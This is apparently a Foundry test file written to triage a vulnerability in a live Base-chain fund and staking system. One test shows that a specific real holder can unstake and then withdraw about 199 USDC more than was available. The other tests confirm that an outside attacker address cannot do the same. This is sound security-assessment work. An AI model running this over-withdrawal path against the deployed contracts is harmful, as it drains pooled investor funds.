// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

interface Vm {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function envString(string calldata) external view returns (string memory);
    function prank(address) external;
    function snapshotState() external returns (uint256);
    function revertToState(uint256) external returns (bool);
}
interface IERC20 { function balanceOf(address) external view returns (uint256); }
interface INFT {
    function getInvestmentValue(address) external view returns (uint256);
    function getPastInvestmentValue(address, uint256) external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function tokenOfOwnerByIndex(address, uint256) external view returns (uint256);
    function ownerOf(uint256) external view returns (address);
    function transferFrom(address, address, uint256) external;
}
interface IFund {
    function getAvailableFundsDetails(address) external view returns (uint256,uint256,uint256);
    function withdraw() external;
    function userNextPayout(address) external view returns (uint256);
    function userTotalWithdrawal(address) external view returns (uint256);
    function carryCollected(uint256) external view returns (bool);
    function payoutInvestorCount(uint256) external view returns (uint256);
    function getPayoutsCount() external view returns (uint256);
    function currentState() external view returns (bytes32);
}
struct StakingPosition { uint256 amount; uint256 value; uint256 duration; uint256 startTimestamp; }
interface IStaking {
    function stakeDetails(address,address) external view returns (StakingPosition memory);
    function unstake(address) external;
    function calculateDiscountForPastInvestmentValue(address,address,uint256) external view returns (uint256);
}
interface IAccount { function execute(address target, uint256 value, bytes calldata data) external payable returns (bytes memory); }

contract FreshCWTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    IERC20 constant USDC = IERC20(0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913);
    IERC20 constant WLTH = IERC20(0x99b2B1A2aDB02B38222ADcD057783D7e5D1FCC7D);
    IFund constant FUND = IFund(0xdddf2D5BD302eBdf72CA29800Cd55B4d27787069);
    INFT constant NFT = INFT(0x70D1ba374e89Be5bB863e35E409f4F47af2c8040);
    IStaking constant STAKING = IStaking(0x5E71a0c7022D02639dFfAA386a0044c51b3B339b);
    address constant HOLDER = 0xA6e5Fde4e6D81FbDa6184cC56E9E031825231d85;
    address constant ATTACKER = address(0xA11CE);
    uint256 constant PIN = 77062031;

    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);
    event log_named_bytes32(string key, bytes32 val);
    event log_named_bytes(string key, bytes val);

    function setUp() public { vm.createSelectFork(vm.envString("BASE_RPC"), PIN); }

    function test_holder_exploit_still_live() public {
        StakingPosition memory pos = STAKING.stakeDetails(HOLDER, address(FUND));
        emit log_named_uint("block_timestamp", block.timestamp);
        emit log_named_uint("holder_nft_value", NFT.getInvestmentValue(HOLDER));
        emit log_named_uint("stake_amount", pos.amount);
        emit log_named_uint("stake_value", pos.value);
        emit log_named_uint("stake_start", pos.startTimestamp);
        emit log_named_uint("stake_duration", pos.duration);
        require(pos.startTimestamp + pos.duration < block.timestamp, "stake not ended");
        emit log_named_uint("fund_usdc_before", USDC.balanceOf(address(FUND)));
        (uint256 availBefore,, uint256 nextGlobal) = FUND.getAvailableFundsDetails(HOLDER);
        emit log_named_uint("avail_before", availBefore);
        emit log_named_uint("global_next_unlock", nextGlobal);
        emit log_named_uint("user_next_payout", FUND.userNextPayout(HOLDER));
        emit log_named_uint("carry4", FUND.carryCollected(4)?1:0);
        emit log_named_uint("carry7", FUND.carryCollected(7)?1:0);
        emit log_named_uint("discount_before", STAKING.calculateDiscountForPastInvestmentValue(HOLDER,address(FUND),70000000));
        vm.prank(HOLDER); STAKING.unstake(address(FUND));
        emit log_named_uint("discount_after", STAKING.calculateDiscountForPastInvestmentValue(HOLDER,address(FUND),70000000));
        (uint256 availAfter,,) = FUND.getAvailableFundsDetails(HOLDER);
        emit log_named_uint("avail_after", availAfter);
        uint256 hb = USDC.balanceOf(HOLDER);
        vm.prank(HOLDER); FUND.withdraw();
        uint256 delta = USDC.balanceOf(HOLDER) - hb;
        emit log_named_uint("holder_draw_delta", delta);
        emit log_named_uint("extra_vs_pre", delta - availBefore);
        emit log_named_uint("fund_usdc_after", USDC.balanceOf(address(FUND)));
        require(delta == availAfter, "payout mismatch");
        require(delta - availBefore == 199160941, "extra mismatch");
    }

    function test_attacker_own_address_fails() public {
        (uint256 a,,) = FUND.getAvailableFundsDetails(ATTACKER);
        emit log_named_uint("attacker_avail_before", a);
        emit log_named_uint("attacker_past_inv_70000000", NFT.getPastInvestmentValue(ATTACKER, 70000000));
        emit log_named_uint("attacker_past_inv_76000000", NFT.getPastInvestmentValue(ATTACKER, 76000000));
        (bool ok1,) = address(STAKING).call(abi.encodeWithSelector(IStaking.unstake.selector, address(FUND)));
        // simulate msg.sender = attacker
        uint256 snap = vm.snapshotState();
        vm.prank(ATTACKER);
        (bool ok2,) = address(STAKING).call(abi.encodeWithSelector(IStaking.unstake.selector, address(FUND)));
        emit log_named_uint("attacker_unstake_success", ok2?1:0);
        vm.revertToState(snap);
        vm.prank(ATTACKER);
        (bool ok3,) = address(FUND).call(abi.encodeWithSelector(IFund.withdraw.selector));
        emit log_named_uint("attacker_withdraw_success", ok3?1:0);
        require(!ok2, "attacker unstake should revert");
        require(!ok3, "attacker withdraw should revert");
    }

    function test_attacker_buys_nft_does_not_help() public {
        uint256 count = NFT.balanceOf(HOLDER);
        emit log_named_uint("holder_nft_count", count);
        uint256 tokenId = NFT.tokenOfOwnerByIndex(HOLDER, 0);
        emit log_named_uint("holder_token_id", tokenId);
        emit log_named_uint("nft_value", NFT.getInvestmentValue(HOLDER));
        // hypothetical: holder transfers NFT to attacker (simulates purchase)
        vm.prank(HOLDER); NFT.transferFrom(HOLDER, ATTACKER, tokenId);
        emit log_named_uint("attacker_nft_value_now", NFT.getInvestmentValue(ATTACKER));
        emit log_named_uint("attacker_nft_past_70000000", NFT.getPastInvestmentValue(ATTACKER, 70000000));
        (uint256 av,,) = FUND.getAvailableFundsDetails(ATTACKER);
        emit log_named_uint("attacker_avail_after_nft", av);
        require(NFT.getPastInvestmentValue(ATTACKER, 70000000) == 0, "past value should be 0");
        require(av == 0, "attacker avail should stay 0");
    }

    function test_holder_smart_account_blocks_attacker() public {
        emit log_named_bytes32("holder_codehash", HOLDER.codehash);
        // direct execute from attacker must revert in SMA7702 (no validation for attacker)
        vm.prank(ATTACKER);
        (bool ok, bytes memory ret) = HOLDER.call(abi.encodeWithSelector(IAccount.execute.selector, address(USDC), 0, abi.encodeWithSignature("balanceOf(address)", HOLDER)));
        emit log_named_uint("attacker_calls_holder_execute", ok?1:0);
        emit log_named_bytes("holder_execute_ret", ret);
        require(!ok, "attacker execute must revert");
    }
}
